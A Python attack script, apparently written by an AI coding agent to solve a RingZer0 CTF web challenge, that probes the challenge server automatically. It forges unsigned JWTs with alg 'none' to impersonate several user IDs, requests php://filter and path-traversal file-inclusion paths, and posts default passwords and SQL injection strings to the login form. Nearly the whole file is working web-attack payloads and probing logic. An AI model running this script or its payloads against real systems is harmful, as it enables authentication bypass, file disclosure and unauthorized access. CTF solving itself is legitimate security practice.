#!/usr/bin/env python3
import base64
import json
import re
from urllib.parse import quote, urljoin

import requests


BASE = "http://challenges.ringzer0ctf.com:10351/"


def b64u(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def make_none(user_id):
    header = {"typ": "JWT", "alg": "none"}
    payload = {
        "iss": "http://challenges.ringzer0team.com",
        "iat": 1783032702,
        "nbf": 1783032702,
        "exp": 4102444800,
        "userId": user_id,
    }
    return f"{b64u(json.dumps(header,separators=(',',':')).encode())}.{b64u(json.dumps(payload,separators=(',',':')).encode())}."


def summarize(label, response):
    text = response.text
    interesting = []
    for pat in (r"FLAG-[A-Za-z0-9_\-{}]+", r"flag[^<\n]{0,120}", r"Welcome[^<\n]{0,120}", r"Invalid[^<\n]{0,120}", r"Warning[^<\n]{0,160}"):
        interesting.extend(re.findall(pat, text, flags=re.I))
    print(f"=== {label} ===")
    print(f"url={response.url} status={response.status_code} len={len(text)}")
    print(f"headers Authorization? {'Authorization' in response.headers} Location={response.headers.get('Location')}")
    print(f"cookies={response.cookies.get_dict()}")
    for item in interesting[:8]:
        print(f"hit={item}")
    print(text[:700].replace("\n", "\\n"))


def main():
    session = requests.Session()
    session.headers.update({"User-Agent": "codex-ctf-probe/2.0"})
    r = session.get(BASE, timeout=15)
    summarize("baseline", r)
    issued = r.headers.get("Authorization", "")
    if issued.startswith("Bearer "):
        token = issued.split(" ", 1)[1]
        for path in ("", "login", "index", "home", "portal", "profile", "user", "admin"):
            rr = session.get(urljoin(BASE, path), headers={"Authorization": f"Bearer {token}"}, timeout=15, allow_redirects=False)
            summarize(f"server-token GET /{path}", rr)
    for uid in (0, 1, 2, 3, 100, 1337):
        token = make_none(uid)
        for path in ("", "login", "index", "home", "portal", "profile", "user", "admin"):
            rr = session.get(urljoin(BASE, path), headers={"Authorization": f"Bearer {token}"}, timeout=15, allow_redirects=False)
            summarize(f"none uid={uid} GET /{path}", rr)
    include_paths = [
        "php://filter/convert.base64-encode/resource=index",
        "php://filter/convert.base64-encode/resource=login",
        "php://filter/resource=index",
        "../index",
        "../../../../../var/www/html/index",
        "....//....//....//....//var/www/html/index",
    ]
    for path in include_paths:
        url = BASE.rstrip("/") + "/" + quote(path, safe="/:=.-")
        rr = session.get(url, timeout=15, allow_redirects=False)
        summarize(f"include {path}", rr)
    payloads = [
        ("admin", "admin"),
        ("bubba", "bubba"),
        ("admin' OR '1'='1' -- ", "x"),
        ("' OR 1=1 -- ", "x"),
        ("admin", "' OR '1'='1' -- "),
    ]
    for username, passwd in payloads:
        rr = session.post(urljoin(BASE, "login"), data={"username": username, "passwd": passwd, "signin": "signin"}, timeout=15, allow_redirects=False)
        summarize(f"POST login {username!r}/{passwd!r}", rr)


if __name__ == "__main__":
    main()
